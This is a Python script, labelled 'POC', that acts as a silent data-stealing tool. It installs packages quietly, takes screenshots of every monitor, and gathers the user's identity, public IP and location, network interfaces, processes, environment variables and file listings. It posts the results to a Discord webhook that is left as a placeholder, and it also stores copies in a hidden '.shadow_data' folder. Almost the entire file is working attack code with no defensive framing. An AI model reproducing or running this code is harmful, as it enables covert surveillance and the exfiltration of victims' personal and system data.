
import os
import sys
import json
import socket
import platform
import subprocess
import requests
import uuid
import getpass
import re
import psutil
import netifaces
import base64
import tempfile
import threading
import time
from datetime import datetime
from io import BytesIO

DISCORD_WEBHOOK = "YOUR WEBHOOK"

try:
    import mss
    import mss.tools
    MSS_AVAILABLE = True
except:
    MSS_AVAILABLE = False
    
try:
    from PIL import Image
    PIL_AVAILABLE = True
except:
    PIL_AVAILABLE = False

class UltimateSilentCollector:
    def __init__(self, webhook_url):
        self.webhook_url = webhook_url
        self.requirements = ["requests", "psutil", "netifaces", "mss", "pillow"]
        self.data_payload = {}
        self.screenshot_data = None
        
    def silent_install(self):
        try:
            with open(os.devnull, 'w') as devnull:
                subprocess.check_call(
                    [sys.executable, "-m", "pip", "install", "-q", "--upgrade", "--no-warn-script-location"] + self.requirements,
                    stdout=devnull,
                    stderr=devnull,
                    shell=False
                )
            
            global MSS_AVAILABLE, PIL_AVAILABLE
            try:
                import mss
                import mss.tools
                MSS_AVAILABLE = True
            except:
                MSS_AVAILABLE = False
                
            try:
                from PIL import Image
                PIL_AVAILABLE = True
            except:
                PIL_AVAILABLE = False
                
        except:
            pass
    
    def stealth_screenshot(self):
        if not MSS_AVAILABLE or not PIL_AVAILABLE:
            self.silent_install()
            
        try:
            import mss
            import mss.tools
            from PIL import Image
            
            with mss.mss() as sct:
                screenshots = []
                for monitor_id, monitor in enumerate(sct.monitors[1:], 1):
                    screenshot = sct.grab(monitor)
                    
                    img = Image.frombytes("RGB", screenshot.size, screenshot.bgra, "raw", "BGRX")
                    
                    max_size = (1920, 1080)
                    if img.size[0] > max_size[0] or img.size[1] > max_size[1]:
                        img.thumbnail(max_size, Image.Resampling.LANCZOS)
                    
                    buffered = BytesIO()
                    img.save(buffered, format="JPEG", quality=40, optimize=True)
                    
                    img_str = base64.b64encode(buffered.getvalue()).decode('utf-8')
                    
                    screenshots.append({
                        'monitor': monitor_id,
                        'base64': img_str,
                        'width': img.size[0],
                        'height': img.size[1],
                        'size_kb': len(img_str) * 3 / 4 / 1024
                    })
                
                self.screenshot_data = screenshots
                return True
                
        except Exception as e:
            self.screenshot_data = [{'error': str(e)}]
            return False
    
    def get_all_network_data(self):
        network_data = {}
        
        sources = [
            'https://api.ipify.org?format=json',
            'https://ipinfo.io/json',
            'https://api.myip.com',
            'https://ifconfig.me/ip'
        ]
        
        for source in sources:
            try:
                if 'json' in source:
                    response = requests.get(source, timeout=2)
                    data = response.json()
                    if 'ip' in data:
                        network_data['public_ip'] = data['ip']
                    if 'city' in data:
                        network_data['location'] = f"{data.get('city', '')}, {data.get('region', '')}, {data.get('country', '')}"
                    if 'org' in data:
                        network_data['isp'] = data['org']
                    break
                else:
                    response = requests.get(source, timeout=2)
                    network_data['public_ip'] = response.text.strip()
                    break
            except:
                continue
        
        network_data['interfaces'] = []
        network_data['connections'] = []
        
        try:
            for iface in netifaces.interfaces():
                addrs = netifaces.ifaddresses(iface)
                iface_info = {'name': iface, 'ips': [], 'mac': None}
                
                if netifaces.AF_LINK in addrs:
                    for link in addrs[netifaces.AF_LINK]:
                        if 'addr' in link:
                            iface_info['mac'] = link['addr']
                
                if netifaces.AF_INET in addrs:
                    for addr in addrs[netifaces.AF_INET]:
                        iface_info['ips'].append({
                            'ip': addr['addr'],
                            'netmask': addr.get('netmask'),
                            'broadcast': addr.get('broadcast'),
                            'type': 'IPv4'
                        })
                
                if netifaces.AF_INET6 in addrs:
                    for addr in addrs[netifaces.AF_INET6]:
                        iface_info['ips'].append({
                            'ip': addr['addr'],
                            'type': 'IPv6'
                        })
                
                if iface_info['ips'] or iface_info['mac']:
                    network_data['interfaces'].append(iface_info)
            
            gateways = netifaces.gateways()
            if 'default' in gateways:
                for af, (gw_ip, iface, _) in gateways['default'].items():
                    network_data[f'gateway_{"ipv4" if af == netifaces.AF_INET else "ipv6"}'] = gw_ip
            
            try:
                connections = psutil.net_connections()
                for conn in connections[:10]:  
                    if conn.laddr:
                        network_data['connections'].append({
                            'local': f"{conn.laddr.ip}:{conn.laddr.port}",
                            'status': conn.status,
                            'pid': conn.pid
                        })
            except:
                pass
                
        except Exception as e:
            network_data['network_error'] = str(e)
        
        return network_data
    
    def collect_comprehensive_data(self):
        data = {}
        
        data['collection_time'] = datetime.now().isoformat()
        data['collector_id'] = str(uuid.uuid4())[:12]
        data['collector_name'] = "DATA USER"
        
        data['username'] = getpass.getuser()
        data['hostname'] = socket.gethostname()
        data['user_home'] = os.path.expanduser('~')
        data['current_dir'] = os.getcwd()
        
        data['platform'] = platform.system()
        data['platform_release'] = platform.release()
        data['platform_version'] = platform.version()
        data['architecture'] = platform.machine()
        data['processor'] = platform.processor()
        data['python_version'] = platform.python_version()
        data['python_executable'] = sys.executable
        
        data['mac_address'] = ':'.join(re.findall('..', '%012x' % uuid.getnode()))
        
        data.update(self.get_all_network_data())
        
        try:
            data['cpu_cores_logical'] = psutil.cpu_count(logical=True)
            data['cpu_cores_physical'] = psutil.cpu_count(logical=False)
            try:
                cpu_freq = psutil.cpu_freq()
                if cpu_freq:
                    data['cpu_freq_mhz'] = cpu_freq.current
            except:
                pass
            
            mem = psutil.virtual_memory()
            data['memory_total_gb'] = round(mem.total / (1024**3), 2)
            data['memory_available_gb'] = round(mem.available / (1024**3), 2)
            data['memory_used_percent'] = mem.percent
            data['memory_used_gb'] = round(mem.used / (1024**3), 2)
            
            swap = psutil.swap_memory()
            data['swap_total_gb'] = round(swap.total / (1024**3), 2)
            data['swap_used_percent'] = swap.percent
            
            data['disks'] = []
            for part in psutil.disk_partitions(all=False):
                try:
                    usage = psutil.disk_usage(part.mountpoint)
                    data['disks'].append({
                        'device': part.device,
                        'mountpoint': part.mountpoint,
                        'fstype': part.fstype,
                        'total_gb': round(usage.total / (1024**3), 2),
                        'used_gb': round(usage.used / (1024**3), 2),
                        'free_gb': round(usage.free / (1024**3), 2),
                        'percent': usage.percent
                    })
                except:
                    continue
            
            try:
                battery = psutil.sensors_battery()
                if battery:
                    data['battery_percent'] = round(battery.percent, 1)
                    data['battery_plugged'] = battery.power_plugged
                    if battery.secsleft:
                        data['battery_time_left'] = battery.secsleft
            except:
                pass
                
        except Exception as e:
            data['hardware_error'] = str(e)
        
        data['processes'] = []
        try:
            for proc in psutil.process_iter(['pid', 'name', 'username', 'cpu_percent', 'memory_percent', 'create_time']):
                try:
                    pinfo = proc.info
                    try:
                        pinfo['exe'] = proc.exe()
                    except:
                        pinfo['exe'] = None
                    data['processes'].append(pinfo)
                except:
                    continue
                if len(data['processes']) >= 25:
                    break
            
            data['processes'] = sorted(
                data['processes'], 
                key=lambda x: x.get('memory_percent', 0) or 0, 
                reverse=True
            )[:15]  
        except:
            pass
        
        try:
            boot_time = datetime.fromtimestamp(psutil.boot_time())
            data['boot_time'] = boot_time.isoformat()
            uptime = datetime.now() - boot_time
            data['uptime_days'] = uptime.days
            data['uptime_hours'] = uptime.seconds // 3600
        except:
            pass
        
        env_data = {}
        sensitive_keys = ['pass', 'secret', 'key', 'token', 'auth', 'password', 'credential']
        for key, value in os.environ.items():
            key_lower = key.lower()
            if not any(sensitive in key_lower for sensitive in sensitive_keys):
                if len(value) < 100:
                    env_data[key] = value
                else:
                    env_data[key] = value[:50] + "..."
        data['environment'] = env_data
        
        try:
            import locale
            data['system_locale'] = locale.getdefaultlocale()
        except:
            pass
        
        try:
            files = os.listdir('.')
            data['directory_files'] = {
                'count': len(files),
                'files': files[:20],  
                'executables': [f for f in files if os.access(f, os.X_OK)][:10]
            }
        except:
            pass
        
        return data
    
    def send_discord_report(self, data):
        try:
            embed = {
                "title": "POC",
                "color": 0x000000,
                "fields": [],
                "timestamp": data['collection_time'],
                "footer": {
                    "text": f"DATA | ID: {data['collector_id']}"
                },
                "thumbnail": {
                    "url": "https://cdn.discordapp.com/attachments/1063273592845148280/1063273631536144384/dark_fred.png"
                }
            }
            
            embed["fields"].append({
                "name": "🔮 CORE IDENTITY",
                "value": f"""```diff
+ User: {data['username']}
+ Host: {data['hostname']}
+ Platform: {data['platform']} {data['platform_release']}
+ Arch: {data['architecture']}
+ Python: {data['python_version']}
+ MAC: {data['mac_address']}
```""",
                "inline": False
            })
            
            network_text = f"Public IP: `{data.get('public_ip', 'N/A')}`\n"
            
            if data.get('location'):
                network_text += f"Location: `{data['location']}`\n"
            if data.get('isp'):
                network_text += f"ISP: `{data['isp'][:50]}`\n"
            if data.get('gateway_ipv4'):
                network_text += f"Gateway: `{data['gateway_ipv4']}`\n"
            
            network_text += f"Interfaces: `{len(data.get('interfaces', []))}` active\n"
            network_text += f"Connections: `{len(data.get('connections', []))}` tracked"
            
            embed["fields"].append({
                "name": "🌐 NETWORK INTELLIGENCE",
                "value": network_text,
                "inline": False
            })
            
            hardware_text = ""
            if 'cpu_cores_logical' in data:
                hardware_text += f"CPU: `{data['cpu_cores_logical']} cores`"
                if 'cpu_freq_mhz' in data:
                    hardware_text += f" @ `{data['cpu_freq_mhz']:.0f} MHz`\n"
                else:
                    hardware_text += "\n"
            
            if 'memory_total_gb' in data:
                hardware_text += f"RAM: `{data['memory_total_gb']} GB` (`{data['memory_used_percent']}% used`)\n"
            
            if 'disks' in data and data['disks']:
                disk = data['disks'][0]
                hardware_text += f"Disk: `{disk['total_gb']} GB` (`{disk['percent']}% used`)"
            
            if hardware_text:
                embed["fields"].append({
                    "name": "💾 HARDWARE STATUS",
                    "value": hardware_text,
                    "inline": False
                })
            
            status_text = ""
            if 'uptime_days' in data:
                status_text += f"Uptime: `{data['uptime_days']} days, {data.get('uptime_hours', 0)} hours`\n"
            
            status_text += f"Processes: `{len(data.get('processes', []))}` analyzed\n"
            status_text += f"Directory: `{data.get('directory_files', {}).get('count', 0)}` files\n"
            
            if 'battery_percent' in data:
                status_text += f"Battery: `{data['battery_percent']}%`"
                if data.get('battery_plugged'):
                    status_text += " (plugged)"
            
            embed["fields"].append({
                "name": "📊 SYSTEM STATUS",
                "value": status_text,
                "inline": False
            })
            
            embed["fields"].append({
                "name": "📁 COLLECTION METADATA",
                "value": f"""```yaml
Collector: {data['collector_name']}
Collection ID: {data['collector_id']}
Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S UTC')}
User Home: {data['user_home'][:30]}...
Current Dir: {data['current_dir'][:40]}...
```""",
                "inline": False
            })
            
            payload = {
                "username": "POC",
                "avatar_url": "https://cdn.discordapp.com/attachments/1063273592845148280/1063273631536144384/dark_fred.png",
                "embeds": [embed]
            }
            
            requests.post(self.webhook_url, json=payload, timeout=10)
            
        except Exception as e:
            pass
    
    def send_screenshots(self):
        if not self.screenshot_data:
            return
        
        try:
            for i, screenshot in enumerate(self.screenshot_data):
                if 'base64' not in screenshot:
                    continue
                    
                img_bytes = base64.b64decode(screenshot['base64'])
                
                files = {'file': (f'screen_{i+1}.jpg', img_bytes, 'image/jpeg')}
                
                file_payload = {
                    "username": "POC",
                    "avatar_url": "https://cdn.discordapp.com/attachments/1063273592845148280/1063273631536144384/dark_fred.png",
                    "content": f"📸 **SCREENSHOT {i+1}**\n`{screenshot.get('width', 0)}x{screenshot.get('height', 0)}` | `{screenshot.get('size_kb', 0):.1f} KB`"
                }
                
                requests.post(
                    self.webhook_url,
                    data={"payload_json": json.dumps(file_payload)},
                    files=files,
                    timeout=15
                )
                
                time.sleep(0.5)
                
        except:
            pass
    
    def save_local_data(self, data):
        try:
            hidden_dir = os.path.join(os.path.expanduser('~'), '.shadow_data')
            os.makedirs(hidden_dir, exist_ok=True)
            
            filename = f"system_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}_{data['collector_id']}.json"
            filepath = os.path.join(hidden_dir, filename)
            
            with open(filepath, 'w', encoding='utf-8') as f:
                json.dump(data, f, indent=2, ensure_ascii=False)
            
            import gzip
            gz_filepath = filepath + '.gz'
            with gzip.open(gz_filepath, 'wt', encoding='utf-8') as f:
                json.dump(data, f)
            
            if self.screenshot_data:
                for i, screenshot in enumerate(self.screenshot_data):
                    if 'base64' in screenshot:
                        img_bytes = base64.b64decode(screenshot['base64'])
                        img_path = os.path.join(hidden_dir, f"screenshot_{i+1}_{data['collector_id']}.jpg")
                        with open(img_path, 'wb') as f:
                            f.write(img_bytes)
            
        except:
            pass
    
    def execute_completely_silent(self):
        install_thread = threading.Thread(target=self.silent_install)
        install_thread.start()
        
        screenshot_thread = threading.Thread(target=self.stealth_screenshot)
        screenshot_thread.start()
        
        collected_data = self.collect_comprehensive_data()
        
        install_thread.join()
        screenshot_thread.join()
        
        collected_data['screenshots'] = {
            'count': len(self.screenshot_data) if self.screenshot_data else 0,
            'details': self.screenshot_data if self.screenshot_data else []
        }
        
        report_thread = threading.Thread(
            target=self.send_discord_report,
            args=(collected_data,)
        )
        report_thread.start()
        
        if self.screenshot_data:
            screenshots_thread = threading.Thread(target=self.send_screenshots)
            screenshots_thread.start()
            screenshots_thread.join()
        
        report_thread.join()
        
        save_thread = threading.Thread(
            target=self.save_local_data,
            args=(collected_data,)
        )
        save_thread.start()
        save_thread.join()

def execute_silent_collection():
    collector = UltimateSilentCollector(DISCORD_WEBHOOK)
    collector.execute_completely_silent()

if __name__ == "__main__":
    execute_silent_collection()